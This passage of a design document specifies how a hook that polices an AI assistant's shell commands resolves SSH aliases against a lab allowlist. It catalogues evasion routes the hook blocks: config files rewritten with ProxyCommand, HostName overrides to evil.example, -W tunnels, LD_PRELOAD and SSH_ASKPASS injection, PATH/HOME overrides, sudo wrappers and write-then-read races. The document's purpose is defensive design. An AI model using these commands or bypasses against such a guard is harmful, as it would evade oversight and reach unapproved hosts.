     parsed → raise a block.** This is the fail-closed correction to an earlier
     draft, which lumped all scan-incompleteness into literal fallback. A file
     that is present but unreadable, or readable but whose grammar the scanner
     cannot classify, or an `Include` that resolves to an existing file the
     scanner cannot follow (including an `Include` chain deeper than the
     scanner's bounded follow depth, a chain that exceeds the
     `_MAX_INCLUDE_FILES`/`_MAX_INCLUDE_BYTES`/`_MAX_INCLUDE_GLOB_MATCHES`
     breadth caps, or an `Include`/`-F` path the scanner
     cannot expand because it carries a `%`-token or `${ENV}` reference),
     *may* carry a `Match exec`/`ProxyCommand` the scan
     did not see; returning `[token]` would then allow an allowlisted-literal
     token (`ssh amd-halo`) to slip through `_require_lab` while the real ssh
     honours the hidden directive. So any uncertainty about the **content** of a
     file that is actually part of the chain fails closed: block, run no
     `ssh -G`. (A test exercises this path with a config the scanner cannot
     parse.)
   - **The config chain is genuinely absent → literal fallback.** When there is
     nothing to scan — no per-user config, no system config, no `-F` file, and
     no `Include` resolves to any existing file — nothing dangerous can be
     present. This is the ordinary machine with no SSH config, and it is the
     only scan outcome that falls back to the literal match (`ssh -G` would
     itself report the literal token here). An `Include` glob that matches no
     file is an absence, not a parse failure, and stays on this branch.
   The scan executes nothing; it only reads text. `ssh -G` is therefore only
   ever invoked on a config proven free of command-execution directives *at scan
   time*, and a config that *does* carry one is **blocked**, never silently
   allowed through literal fallback. This is the decisive mitigation the task
   requires: **no `ssh -G` on configs that can execute commands, and no allow of
   a config that can.** The "at scan time" qualifier matters in two ways. A
   write by an earlier command on the same line is closed by "Config-chain
   modification earlier on the line" below. A write that races from *outside*
   the analysed line — a background process, a concurrent tool call, a symlink
   swap between the scan and the `ssh -G` reread — is **not** closed by this
   design as written: unless the approver requires the isolated-snapshot
   closure of Open question #6, the claim that resolution never runs an
   assistant-controlled command holds only for configs that do not change
   between the two reads. The decision belongs in the plan before
   implementation, and the matching success criterion is stated either way.
4. **Run `ssh -G` with the forwarded options in their original command-line
   positions around `<alias-with-user@-but-without-:port>`** (see "Option region
   and order" under "Faithful resolution": options that preceded the
   destination stay before it, options that followed it stay after it) with
   a short timeout and captured output, mirroring the `Git.run` error handling.
   **The remote user is preserved, not stripped.** SSH config matching keys on
   the login user — a `Match user attacker` block can add a `ProxyJump` or
   rewrite `HostName` — so `ssh -G` must resolve under the same user the real
   command uses, or `ssh attacker@amd-halo-ci` would route through a `Match
   user` hop that `ssh -G amd-halo-ci`, resolved as the default user, never
   sees. The resolver therefore keeps a `user@` prefix on the destination it
   hands to `ssh -G` (`ssh -G attacker@amd-halo-ci`) and forwards an explicit
   `-l <user>` when the command carries one (`-o User=<value>` is already
   forwarded by the non-rejected-`-o` rule). Only the `:port` suffix is stripped.
   The subprocess runs with `cwd=ctx.command_cwd`,
   so `cd /tmp; ssh -F config amd-halo-ci` resolves `/tmp/config` — the file the
   real ssh reads and the file step 3 scanned — not a `config` next to the hook
   process. The forwarded options are exactly the set
   pinned under "Faithful resolution" below (`-F`, a `-l` login name, and the
   host/config-selecting `-o` values); the routing and command-executing `-o`
   forms are already refused before resolution, so they never reach this call.

   **A resolution failure falls back to the literal match only when step 3 found
   the config chain genuinely absent.** `ssh -G` can fail to launch, time out, or
   exit non-zero; the literal fallback (returning `[token]`) is safe *only* when
   the literal token is provably what ssh would resolve — which requires that
   **nothing** in the effective config could rewrite the destination. Two
   conditions each defeat that, and either one makes a failure block:
   - **A host/config-selecting override on the command line.** `-F`, a `-l`/`user@`,
     or a host-selecting `-o` (`HostName`, `Port`, `User`, `HostKeyAlias`, …)
     redirects the effective destination, so returning
     `[amd-halo]` for `ssh -o HostName=evil.example amd-halo` would let
     `_require_lab` clear the allowlisted literal while the real ssh connects to
     `evil.example` — the exact hole the forwarding contract exists to close,
     reopened whenever an attacker can force `ssh -G` to fail.
   - **A reachable config chain that step 3 scanned.** Even a *bare* destination
     with no command-line override is unsafe when a config file exists: the step-3
     scan proves only that the chain carries no *command-executing* directive — it
     does **not** inspect `HostName`/`ProxyJump`/`Match` *host-rewriting*
     directives, which only `ssh -G` resolves. A clean config `Host amd-halo` /
     `HostName evil.example` passes the scan, yet if `ssh -G amd-halo` then times
     out, returning `[amd-halo]` clears the allowlist while the real ssh connects
     to `evil.example`. So a bare-destination resolution failure falls back to the
     literal match **only** when step 3 reported the config chain genuinely absent
     (no per-user config, no system config, no `-F`, no `Include` match) — where
     the literal token is provably the effective destination because there is no
     config to rewrite it. When step 3 found a reachable config, a resolution
     failure **blocks**.

   So a launch-failure/timeout/non-zero exit **blocks** when any host/config-
   selecting override is present *or* when step 3 found a reachable config, and
   falls back to the literal match only for a bare destination with no such
   override **and** a genuinely-absent config chain (`ssh amd-halo` on a node with
   no SSH config at all), where the literal token is the effective destination. (A
   zero-exit but malformed or incomplete answer already blocks — step 5.)
5. **Parse** the `key value` lines of the output (ssh prints keys lowercased,
   one per line) and **validate the schema strictly**. Read `hostname`,
   `proxyjump`, `proxycommand`. A successful `ssh -G` prints exactly one
   `hostname` line; a zero-exit output that is **missing** the `hostname` line,
   or carries a **duplicate** or **malformed** `hostname`/`proxyjump`/
   `proxycommand`, or that the parser otherwise cannot classify, is **not** a
   trustworthy resolution and **blocks**. It is not treated as a resolution
   failure that falls back to the literal match: literal fallback (step 4) is
   reserved for the launch-failure and non-zero-exit cases, where the resolver
   got *no* answer at all. A zero-exit answer the resolver cannot trust fails
   closed, because returning `[token]` on a malformed answer would clear an
   allowlisted literal that the resolver never actually resolved.
6. **ProxyCommand from the resolved config.** If `proxycommand` is present and
   not `none`, the session is routed through an arbitrary command whose
   destination cannot be verified — raise a block, exactly as the existing
   command-line `-o ProxyCommand` check does. (In practice step 3 has already
   blocked such a config when it scanned it, but this is a belt-and-braces check
   on the resolved output.)
   **Forwarding and control never ride on an alias (review follow-up).** On the
   base branch `ssh -W evil.example:443 amd-halo-ci` is **blocked**, because
   `amd-halo-ci` is not a literal allowlisted name; with resolution alone it
   would resolve to `amd-halo` and be **allowed** while `-W` still tunnels to
   `evil.example:443`. The same newly-allowed path exists for `-L`/`-R`/`-D`/`-w`,
   for the control socket (`-S`/`-O`, `-M`), for their `-o` spellings
   (`LocalForward`, `RemoteForward`, `DynamicForward`, `Tunnel`, `TunnelDevice`,
   `ControlMaster`, `ControlPath`), and for the same directives written in the
   alias's config block — a `ControlPath` alone suffices, because the client
   first tries an existing master socket at that path, whose connection may lead
   anywhere. So when forwarding or control is present — on the command line
   (inside the option region, see "Option region and order"), or in the resolved
   `ssh -G` output (any `localforward`, `remoteforward` or `dynamicforward` line,
   or a `tunnel`, `controlmaster` or `controlpath` value other than the default
   the trusted ssh prints; a test fixture pins those default spellings) —
   resolution may only **add** a block, never an allow: the resolved hosts must
   pass `_require_lab` as usual **and** every original destination token (the
   positional host and each `-J` hop) must pass the literal `_require_lab` as
   well. The decision is then never more permissive than the base branch's for
   these commands — `ssh -W evil.example:443 amd-halo-ci` stays blocked — while
   the pre-existing allowlisted-literal case (`ssh -W evil.example:443 amd-halo`,
   allowed today) is unchanged and remains Open question #7.
7. **ProxyJump hops, with an explicit depth/cycle policy (thread #4).** If
   `proxyjump` is present and not `none`, each hop must itself be allowlisted.
   Resolve hops iteratively, not by open recursion, bounded by two named
   constants and a visited set so a cyclic config (`Host a ProxyJump b` /
   `Host b ProxyJump a`) cannot spin:
   - `_MAX_PROXYJUMP_DEPTH` (default 10) caps how many hop levels are followed.
   - `_MAX_SSH_RESOLUTIONS` (default 16) caps the total number of `ssh -G`
     invocations across one top-level destination (primary alias + all hops).
   - A `visited` set of hop specs (normalised) is carried solely to *detect* a
     cycle: when a hop is already in `visited` the resolver **raises a block**,
     it does not skip the repeated hop. Skipping it would return a
     partially-checked chain — with `a -> b -> a`, the second `a` would be
     dropped and the command allowed whenever the repeated token is itself
     allowlisted, even though the chain beyond it was never fully verified.
     Blocking is the fail-closed outcome the failure-mode table and the
     depth/invocation caps below already require for a cycle.
   Each hop is resolved by the same steps 2–6 (same trusted ssh, same config
   scan, same `ssh -G` in the same cwd; the step-1 environment refusal has
   already been applied once to the whole command), **but with a hop-specific,
   OpenSSH-faithful option set — not the target's `-o` options.** OpenSSH builds the implicit jump connection from the jump host's own
   config entry; it does **not** forward the target's `-o HostName=…` (or other
   target host-selecting `-o`) to the hop. Reusing the target's options would
   let `ssh -o HostName=amd-halo evil-jump` (target overridden to an allowlisted
   name) resolve the *hop* `evil-jump` as though it were `amd-halo`, hiding a
   non-allowlisted jump. So a hop is resolved with `ssh -G <hop>` carrying only
   the options OpenSSH applies to the jump connection — the shared `-F`
   config-file selector (which governs the whole invocation) — and **none** of
   the target's `-o` host-selecting values, nor the target's `-l`/`user@` login
   (a hop carries its own `user@` from the `-J user@hop` spec or its own config,
   not the target's, so a target `-l`/`user@` cannot steer a hop's `Match user`
   route either). The hop's `hostname` comes from its
   own resolved config, and that resolved `hostname` is added to the returned
   list so `_require_lab` checks it. When the depth cap, the invocation cap, or
   a cycle is hit, **raise a block**: the hop could not be
   fully resolved, so the real SSH route runs through an unverified chain, and
   treating the unresolved hop as a literal would wrongly clear it whenever that
   literal token happens to be allowlisted even though the chain beyond it is
   unknown. Blocking is fail closed and bounds the work — never literal-match an
   unresolved hop.
8. **Return** `[resolved_hostname] + resolved_hop_hosts`.

Then in `_check_ssh_family`, replace the final

```
for host in hosts:
    _require_lab(host, prog, ctx)
```

with a pass that expands each host through `_resolve_ssh_destination` and calls
`_require_lab` on every resolved host. `_check_ssh_family` now takes the command's
captured `env` (the leading `VAR=value` assignments) and forwards it to the resolver
for the step-1 override refusal; the dispatcher already has `env` in hand from
`unwrap_with_env` and simply passes it through (`_check_ssh_family(prog, argv, env,
ctx)`). The returned audit string should report the hosts actually checked.

**The `-J` jump hops join this same pass (thread #1 follow-up — the `-J`
contradiction).** Today the option loop calls `_require_lab(hop, …)` on each `-J`
value **immediately**, before the final host loop. If only the final loop were
replaced, `ssh -J amd-halo-ci amd-halo` would reject the jump-host alias
`amd-halo-ci` against the literal allowlist *before* `_resolve_ssh_destination`
could expand it — contradicting the next sentence here and the success criterion
that jump-host aliases resolve. So the `-J` hops are **no longer matched in the
option loop**: that immediate `_require_lab` call is removed, and each `-J` hop
(split on `,`, in command-line order) is collected into the same destination list
as the positional host(s) and expanded through `_resolve_ssh_destination` — which
itself follows that hop's own `ProxyJump` chain under the step-7 depth/cycle bound —
then matched by `_require_lab`. Every ssh destination the command names — the
positional host, an `-o HostName=`-resolved host, a `-J` jump hop, and any
`ProxyJump` hop — therefore reaches `_require_lab` only *after* resolution, through
one uniform resolve-then-require pass. (The option loop keeps its *rejections*: a
command-executing `-o` form, `scp -S`, and the rsync transport flags are still
refused inline before any resolution.)

### Failure-mode contract at a glance

The resolver has exactly two non-allow outcomes, and the rule distinguishing them
is a single principle: **block whenever something dangerous is present or might be
present, and fall back to the literal match only when nothing dangerous can be
proven present** (so the guard is never more permissive than today's base branch).
Every condition the steps above define maps to one of the two outcomes; this table
consolidates them so the contract can be audited in one place rather than
reconstructed from the prose.

| Condition | Outcome | Where |
| --- | --- | --- |
| `HOME`/`PATH`, or a loader/helper var (`LD_PRELOAD`, `LD_LIBRARY_PATH`, `LD_AUDIT`, `DYLD_INSERT_LIBRARIES`, `DYLD_LIBRARY_PATH`, `SSH_ASKPASS`, `SSH_ASKPASS_REQUIRE`), set or unset for the command — leading, earlier on the line, or via `source`/`.`/`eval` (incl. `env -i`/`-u`, `unset`) | **Block** | Step 1 |
| Command-executing `-o` (`ProxyCommand`/`ProxyJump`/`LocalCommand`/`PermitLocalCommand`/`KnownHostsCommand`), `scp -S`, rsync transport flags | **Block** (before resolution) | Faithful resolution |
| Provider `-o` (`PKCS11Provider`/`SecurityKeyProvider`) on the line, or those keys in a scanned config — the real ssh `dlopen`s an attacker-named library that `ssh -G` never loads | **Block** (before resolution) / **Block** | Faithful resolution / Step 3 |
| Config-source `-o` key (`Include`) that adds an unscanned config file | **Block** (before resolution) | Faithful resolution |
| Command-executing directive detected in a readable config | **Block** | Step 3 |
| Canonicalization enabled — `-o CanonicalizeHostname=`(≠`no`)/`CanonicalDomains=`/`CanonicalizePermittedCNAMEs=` on the line, or those keys in a scanned config (resolver `ssh -G` would perform DNS to an unallowlisted domain) | **Block** | Faithful resolution / Step 3 |
| Reachable config present but unreadable/unparseable, or an un-followable / token / `${ENV}` / over-depth `Include` | **Block** | Step 3 |
| Config chain written earlier on the same line — incl. an absolute-`Include` target and a config-writing command substitution (TOCTOU) | **Block** | Config-chain modification |
| `getpwuid(getuid())` unresolvable, or a relative `-F`/config path with unknown cwd | **Block** | Steps 3-4 (`require_cwd`) |
| `ssh -G` zero-exit but output missing/duplicate/malformed `hostname`/`proxyjump`/`proxycommand` | **Block** | Step 5 |
| Resolved `hostname` not allowlisted, resolved `proxycommand` ≠ `none`, or a resolved `proxyjump` hop not allowlisted | **Block** | Steps 6-7 |
| ProxyJump depth cap, invocation cap, or cycle exhausted | **Block** | Step 7 |
| `argv[0]` path-qualified, or the resolver's `ssh` absent / outside `SYSTEM_PREFIXES` | **Literal fallback** | Step 2 |
| The ssh-family name's lookup redefined earlier on the line via the shell hash table (`hash -p`/`hash -r`/`hash -d`) | **Literal fallback** (never resolved) | Step 2 |
| A uid-changing wrapper (`sudo`, `doas`) was stripped from the command | **Literal fallback** (never resolved) | Privilege-changing wrappers |
| `ssh -G` fails (`OSError`/`SubprocessError`/timeout/non-zero exit) **and** the command carries a host/config-selecting override (`-F`, `-l`/`user@`, host-selecting `-o`) **or** step 3 found a reachable config chain | **Block** | Step 4 |
| `ssh -G` fails (`OSError`/`SubprocessError`/timeout/non-zero exit) for a bare destination with no host/config-selecting override **and** step 3 found the config chain genuinely absent | **Literal fallback** | Step 4 |
| Config chain genuinely absent (no user/system config, no `-F`, `Include` glob matches nothing) | **Literal fallback** | Step 3 |
| rsync daemon-mode (`host::module`) or `rsync://` destination (no ssh) | **Literal fallback** (never resolved) | Faithful resolution |
| scp/sftp binary untrusted, or its compiled-in ssh helper not statically found exactly once / not the `ssh` installed beside it / missing / outside `SYSTEM_PREFIXES` | **Literal fallback** (never resolved) | Step 2 |
| `sftp -S`, `sftp -D` (or `scp -D`) replaces or bypasses ssh | **Literal fallback** (never resolved) | Step 2 |
| The resolver's ssh has no `_KNOWN_SSH_SYSCONF` entry for its prefix, or embeds no, several, or a different system config path than that entry | **Literal fallback** (never resolved) | Step 3 (system config path) |
| Forwarding/control present (`-W`/`-L`/`-R`/`-D`/`-w`/`-S`/`-O`/`-M`, their `-o` keys, or in the resolved config) | Resolved hosts **and** literal tokens must all be allowlisted (resolution can only add a block) | Step 6 |
| ssh: option-like token in the remote-command region | Not forwarded (command data); command-executing `-o` refusal still applies | Option region and order |
| scp/sftp: option-like token after the first operand | **Block** (option region not portable) | Option region and order |

"Literal fallback" is not an allow: it hands the original token to `_require_lab`,
which still blocks a non-allowlisted literal. It is permissive only in the sense
that it reproduces the base branch's decision for that destination, which is the
most the guard can do without resolution it could not safely perform.

### Command-scoped environment (thread #2)

`unwrap_with_env(argv)` strips the leading `VAR=value` assignments off the command
and returns them separately; today `_check_ssh_family` is called without them, so
`HOME=/tmp/evil ssh amd-halo` or `PATH=/tmp ssh amd-halo` reaches the check with
those assignments invisible. For alias resolution this matters: the real `ssh` runs
under the overridden environment, so `PATH=/tmp` makes it an attacker `ssh` on the
front of `PATH`, while a `ssh -G` the resolver ran under the hook's own `PATH`
would resolve through a different program entirely. (`HOME` does not redirect which
config `ssh` reads — OpenSSH locates it via the passwd home, step 3 — but it is
refused too, as belt-and-braces.)

Decision: forward `env` into `_check_ssh_family`, and in resolver step 1 **refuse**
(block) when `env` assigns `HOME` or `PATH`. This is the fail-closed
choice: the guard does not try to reproduce an arbitrary overridden environment, and
it never runs `ssh -G` under an attacker-chosen `PATH`/`HOME` (which would be exactly
the command-execution path thread #3 closes). The refusal is symmetric with the
existing rsync transport-env refusal in `_check_ssh_family`/the dispatcher. The
loader and local-helper variables that alter the `ssh` process itself —
`LD_PRELOAD`, `LD_LIBRARY_PATH`, `LD_AUDIT`, `DYLD_INSERT_LIBRARIES`,
`DYLD_LIBRARY_PATH`, `SSH_ASKPASS` and `SSH_ASKPASS_REQUIRE` — are refused on the
same step-1 footing as `HOME`/`PATH`, in every form the gate covers (leading, set
earlier on the line, through a `source`/`.`/`eval`, and the `env -i`/`-u` wrapper
markers): each can inject code into the real `ssh` or make it spawn a local
helper — a change the resolver's `ssh -G`, run without those variables, cannot
see — so an attacker could make the real command behave unlike the resolved host.
Only genuinely inert assignments (`LANG`, `TERM`, a `SendEnv`/`SetEnv`-style
variable that reaches only the *remote*, …) do not affect local binary, library
or config selection and are left alone. Regression tests cover
`LD_PRELOAD=/tmp/x.so ssh amd-halo` and `SSH_ASKPASS=/tmp/x ssh amd-halo`
(blocked).
`env -i` / `env -u PATH` / `env -u HOME` wrapper forms clear or unset those
variables without an assignment, changing which binary or config applies just as an
assignment would, so the dispatcher treats those `env` flag forms as overrides too
(block), not only the `VAR=value` forms `unwrap_with_env` captures. This needs an
explicit extension of the wrapper contract, because today the stripping loses the
signal: `_env_option_end` skips `env -i` as an ordinary flag and consumes the
variable after `env -u` (so `env -u PATH ssh …` hands back `ssh …` with an empty
`env`), and neither fact reaches `_check_ssh_family`. So `unwrap_with_env` /
`_env_option_end` must surface an override marker the resolver's step-1 gate reads
whenever the `env` wrapper carries `-i` / `--ignore-environment`, or a `-u` /
`--unset` of **any name in the step-1 refused set** — `HOME`, `PATH` and every
loader/local-helper variable listed above (`LD_PRELOAD`, `LD_LIBRARY_PATH`,
`LD_AUDIT`, `DYLD_INSERT_LIBRARIES`, `DYLD_LIBRARY_PATH`, `SSH_ASKPASS`,
`SSH_ASKPASS_REQUIRE`) — in every spelling `_env_option_end` already parses
(separate, attached, `=`-joined, and long-prefix). Unsetting an inherited
`LD_PRELOAD` or `SSH_ASKPASS` makes the real ssh run under a different
environment from the resolver's `ssh -G` just as setting one does, so the marker
must not be narrower than the refused set; the implementation should derive both
from one named constant so they cannot drift. The marker rides alongside `env`
on the `BashContext`, and step 1 blocks on it exactly as on an assigned
`HOME`/`PATH`. Regression tests cover `env -i ssh amd-halo`, `env -u PATH ssh
amd-halo`, `env -u HOME ssh amd-halo`, `env -u LD_PRELOAD ssh amd-halo` and
`env -u SSH_ASKPASS ssh amd-halo` (all blocked).

### Preceding HOME/PATH assignments (review follow-up)

The leading-assignment capture does not see `HOME`/`PATH` set by an earlier
simple command on the same line. Two forms matter, and both reach
`_check_ssh_family` with an empty `env` while the real ssh runs under the changed
value:

- **A plain assignment:** `PATH=/tmp; ssh amd-halo` or `HOME=/tmp/evil; ssh
  amd-halo`. A bare `PATH=/tmp` assignment changes the shell's own command
  lookup for the rest of the line, so the later `ssh` is found in `/tmp` — the
  value need not be *exported* to redirect which binary runs. `HOME` likewise
  persists as a shell variable.
- **An export:** `export HOME=/tmp/evil; ssh amd-halo` or `export PATH=/tmp; ssh
  amd-halo`. `_check_exported_env` in `exfil_bash_dispatch.py` refuses only git
  repository-selecting/transport variables, rsync transport variables and
  `TAR_OPTIONS` at the export; `HOME` and `PATH` exports are allowed (its own
  error text even suggests `export PATH=$PATH:/x`), and `set -a`/`set -o
  allexport` is already refused outright.

Decision: do **not** refuse these assignments/exports at the point they occur —
that would block common, harmless lines that never run ssh. Instead, track the
names **assigned or exported** so far through the command list, the same way the
dispatcher's command loop in `exfil_bash_dispatch.py` already tracks the
effective directory through a `cd` (including restoring it when a `( … )`
subshell closes), and carry them on the `BashContext` handed to
`_check_simple_command` (as `ctx.at(cwd)` carries the directory today). A
preceding simple command whose assignment prefix, or whose `export`/`declare`/
`typeset`/`readonly` operands, name `HOME` or `PATH` adds that name. The
`declare`/`typeset`/`readonly` builtins assign a shell variable **whether or not
`-x` is given** — `declare PATH=/tmp` changes the shell's own command lookup for
the rest of the line exactly as a bare `PATH=/tmp` assignment does, and
`declare HOME=/tmp; export HOME` then changes the child's config environment — so
the tracker must treat a `declare`/`typeset`/`readonly` *assignment* to `HOME` or
`PATH` as adding that name regardless of the `-x` flag, in every spelling
(assignment, the `+=` append form, and the option-cluster spellings such as
`declare -gx`). A reader that inspects only `-x` would miss `declare PATH=/tmp`.
If the operands of such a builtin cannot be parsed confidently (an unusual option
spelling, a computed name), it is treated as unknown — as if both names were set —
the conservative direction. An `unset HOME`/
`unset PATH` (and `export -n HOME`/`export -n PATH`) **also adds** the name:
clearing the variable changes the command environment the real ssh inherits and
the shell's own command lookup (an unset `PATH` makes the shell search a built-in
default path), while the resolver still runs under the hook's `PATH`/`HOME`, so a
clear is an override in exactly the way an assignment is. Removing a name from the
set is never required — keeping it is the fail-closed direction — so neither
`unset` nor `export -n` ever *clears* a tracked name; they only ever add. When
`HOME` or `PATH` is in that set at an ssh-family command, step 1 blocks, exactly
as for a leading assignment. The same tracking and block apply to the
loader/local-helper names listed under "Command-scoped environment"
(`LD_PRELOAD`, `LD_LIBRARY_PATH`, `LD_AUDIT`, `DYLD_INSERT_LIBRARIES`,
`DYLD_LIBRARY_PATH`, `SSH_ASKPASS`, `SSH_ASKPASS_REQUIRE`): a preceding
assignment, export, `unset`/`export -n`, `source`/`.`, or `eval` that touches one of
them adds it to the set, and an ssh-family command after it blocks. A
substitution body, which is analysed after the
list, is analysed with the set treated as "unknown", i.e. as if both were set —
the analogue of the existing `ctx.at(None)` rule for a line that changes
directory.

**`source`/`.` and `eval` fail closed.** A sourced file can assign or
export `HOME`/`PATH` where the dispatcher cannot see it, so a `source <file>` (or
`. <file>`) anywhere earlier on the line is treated as having set **both** names
— the same "unknown ⇒ as if set" rule as a substitution body. An earlier
**`eval`** is treated identically: `eval` runs its argument in the parent shell,
so `eval 'PATH=/tmp'; ssh amd-halo-ci` (or any `eval` whose text could assign or
export `HOME`/`PATH`) changes the shell's lookup and environment for the real
`ssh` exactly as a bare assignment or a `source` does, yet reaches
`_check_ssh_family` with an empty `env`. `eval` is already in `SHELLS` and the
dispatcher recurses into its argument (the existing `test_eval_is_followed`
exercises `eval "curl …"`), so the preceding-state tracker marks an earlier
`eval` anywhere on the line as having set **both** names under the same "unknown
⇒ as if set" rule — the dispatcher does not attempt to prove the eval'd text
leaves `HOME`/`PATH` untouched. Any ssh-family
command after a `source`/`.` or an `eval` on the same line is therefore blocked
by step 1. This is the simple fail-closed answer the reviewer asked for and it
carries regression tests (`source env.sh; ssh amd-halo` and
`eval 'PATH=/tmp'; ssh amd-halo-ci`, both blocked); it is no longer an open
question. (If the sourced/eval'd text provably
touches neither name the block is conservative, but a `source; ssh` / `eval …;
ssh` on one line is rare and the safe direction is to refuse it rather than parse
arbitrary sourced or eval'd text.)

The same command loop also records one more preceding effect, routed to a
different outcome: a **`hash` builtin that redefines an ssh-family name's
lookup**. `hash -p <path> <name>` points the shell's command hash for `<name>`
at `<path>`, and `hash -r`/`hash -d <name>` clears it; in every case a later bare
`<name>` runs a binary the resolver's `shutil.which("<name>")` (which reads only
`PATH`) cannot see. Unlike a `HOME`/`PATH` override, a redefined lookup does not
make the resolver read a different *config* — it makes the real command run a
different *executable* — so it does not block at step 1; it marks that name's
lookup untrusted and the resolver takes the step-2 literal fallback (never
resolving), exactly as for a path-qualified `argv[0]`. A `hash` operand the
dispatcher cannot parse confidently is treated as a redefinition (the
conservative direction). See step 2 for why literal fallback is the safe
outcome here and how it relates to the family-executable gap of Open question #2.

Scope of the tracking: one Bash tool call. Shell state other than the working
directory does not persist between Bash tool calls, so an assignment, export, or
`hash` redefinition cannot reach an ssh in a later call.

### Privilege-changing wrappers (review follow-up)

`unwrap_with_env` (in `exfil_bash_lex.py`) drops every program in `WRAPPERS` —
including `sudo` and `doas`, with their value flags such as `sudo -u <user>` —
before `_check_ssh_family` sees the command, and it returns no record of which
wrappers it removed. So `sudo -u root ssh amd-halo-ci` reaches the resolver as
`ssh amd-halo-ci`. The resolver would then resolve under the hook's uid, its
passwd home and its `PATH`, while the real ssh runs as another user, reads *that*
user's `~/.ssh/config` and may find a different binary. An alias that the
invoking user's config maps to an allowlisted host, but the target user's config
maps elsewhere, would be **allowed** — a new permissive path the base branch does
not have, because the base branch never resolves.

Decision: `unwrap_with_env` must report that a uid-changing wrapper (`sudo`,
`doas`) was stripped (a marker on the result, carried to `_check_ssh_family` the
same way as the `env -i`/`-u` marker), and the resolver then **does not
resolve**: it returns `[token]` (literal fallback), exactly as for a
path-qualified ssh (step 2). That reproduces the base branch's decision for the
command, so it adds no vector; blocking `sudo ssh <allowlisted>` outright would be
stricter than today and is left as Open question #8. Literal fallback is safe
here only because the token is then literal-matched, never resolved: the
invoking user's config is not the one the command reads, so neither the step-3
scan nor `ssh -G` would describe it.

The other wrappers in `WRAPPERS` keep the uid, so the real ssh reads the same
passwd-home config the resolver scans. `command -p ssh` changes only the
executable lookup (the shell's default `PATH`), which the resolver's own
trusted-ssh rule already treats as immaterial to the resolved host — the config
chain decides it, exactly as for scp/sftp's compiled-in ssh (step 2) — and the
executable the shell runs is the pre-existing gap of Open question #2. Those
wrappers therefore resolve normally. Regression cases cover
`sudo -u root ssh amd-halo-ci` and `doas ssh amd-halo-ci` (literal-matched, so
blocked because `amd-halo-ci` is not itself allowlisted, even where the invoking
user's config would resolve it to `amd-halo`) and `sudo ssh amd-halo` (allowed,
as today).

### Config-chain modification earlier on the line

The static scan proves a config free of command-executing directives *at the
moment it reads it* — but the hook analyses the whole shell line before any
command on it runs, so a command earlier on the line can rewrite a file in the
reachable config chain after the scan and before the real ssh reads it:
`printf 'ProxyCommand touch /tmp/pwned\n' > ~/.ssh/config; ssh amd-halo`. The
scan reads the old (clean) config, authorises `ssh -G`, and `_require_lab`
clears the allowlisted literal, yet the real ssh reads the rewritten file and
honours the injected directive. This defeats step 3's stated guarantee that no
*allowed* command keeps a command-executing config.

Decision: a write to the reachable config chain earlier on the same line
poisons the scan, so it fails closed. Tracked the same way as the `cd` and the
assignment/export set — one Bash tool call, carried on `BashContext` — the
dispatcher marks the config chain "possibly modified" when an earlier command on
the line could write into it: a redirection (`>`/`>>`) whose target, or a
`cp`/`mv`/`tee`/`install`/`dd of=` destination, resolves (in `ctx.command_cwd`,
expanding `~` via the passwd home) to a path **in the reachable config chain**.
That chain is the *full* set the static scan resolves for this invocation
(`~/.ssh/config` and the derived system config when no `-F` is present, or the
`-F` file alone when one is — step 3's OpenSSH-faithful root selection), **plus**
every file reached through an `Include` directive, **wherever it points** — and,
for the poison check only, the default `~/.ssh/config` and system config are
treated as in-chain even under a `-F` that suppresses them, since over-poisoning
a write is the fail-closed direction. An absolute `Include /tmp/extra.conf` makes
`/tmp/extra.conf` part of the chain, so `printf 'ProxyCommand …' > /tmp/extra.conf;
ssh -F /tmp/base.conf amd-halo` must poison the scan too. A write to a path the
scan has not yet established as part of the chain, but that an `Include` *pattern*
already read could later match (an `Include /tmp/*.conf` with a write that creates
`/tmp/new.conf`), is also a possible modification: the poison set is every path
the scanned `Include` directives name or glob, **including currently-absent
targets**.

**The poison rule is conservative, not an enumerated write-form allowlist.**
Redirections and the explicit copy/write tools above (`cp`/`mv`/`tee`/`install`/
`dd of=`) are the *recognised-write* forms whose target can be read directly and
compared against the chain. But they are not the whole mutation surface: an
in-place editor (`sed -i`, `perl -i`, `ed`), a truncating or linking tool
(`truncate`, `ln`, `ln -sf`), or a short interpreter one-liner
(`python -c '…'.write(…)`, `sh -c '… > …'`) can rewrite a reachable config
without matching any recognised form. So the dispatcher does **not** decide
"poison" only when it recognises a write; it decides "no poison" only when every
earlier command on the line is **proven not to** write into the chain — a command
whose effect on the config chain the dispatcher cannot rule out poisons the scan.
Concretely: a recognised-write form whose resolved target is in the chain
poisons; a recognised read-only/known-safe command (an `ssh` with no redirection
into the chain, a pure query like `echo`/`cat` with no redirection into the
chain, a `cd`) does not. **`scp`, `sftp` and `rsync` are not read-only**: each
writes local files (`scp amd-halo:/tmp/config ~/.ssh/config; ssh amd-halo`
replaces the user config before the later ssh reads it, as does an `sftp` batch
`get` or an `rsync` whose destination is local). An earlier `scp`/`rsync` poisons
unless every local destination it names is parsed and resolves outside the
chain (rsync's local destination is its last positional; scp's is its last
positional when that is not a remote spec), and an earlier `sftp` — whose local
writes are driven by a batch file or stdin the dispatcher does not parse —
always poisons. And **any other earlier command** — an unrecognised tool, a recognised tool
used in an unrecognised way, an in-place mutator, a write whose target cannot be
resolved (a variable path, an unparsed redirection) — is treated as a possible
write and **poisons** (block). The default is poison; only a provably
non-writing command clears it.

**The ssh-family command's own redirections count too.** The shell opens a
command's redirections before it starts the program, so `ssh amd-halo-ci >
~/.ssh/config` truncates the user config before the real ssh reads it, while the
scan (and `ssh -G`) saw the old contents. Truncation is not harmless: if the old
config mapped `Host amd-halo-ci` to `HostName amd-halo`, resolution clears
`amd-halo`, yet the real ssh — reading an empty config — connects to the literal
`amd-halo-ci`, whatever DNS makes of it. So the poison check also examines the
redirections of the ssh-family command being checked (and of the other commands
in the same pipeline, which the shell starts concurrently): any redirection
whose target resolves into the chain, or cannot be resolved, poisons the scan
exactly as an earlier write does. A regression case covers `ssh amd-halo-ci >
~/.ssh/config` and `ssh amd-halo-ci 2>> /etc/ssh/ssh_config` (blocked).

**A command substitution is evaluated for the same poison, before the ssh check.**
A substitution body runs before the command that contains it, yet the dispatcher
analyses it after the simple-command list, so `: "$(printf 'ProxyCommand …' >
~/.ssh/config)"; ssh amd-halo` would otherwise scan the old config before the
substitution is visited. The config-chain-modified mark is therefore set from a
substitution body that could write into the chain exactly as from a plain command;
and — matching the "unknown ⇒ as if set" rule already used for the `HOME`/`PATH`
set and the `ctx.at(None)` cwd rule — any substitution earlier on a line that then
runs an ssh-family command, whose write target cannot be *proven* outside the
chain, poisons the scan (block).

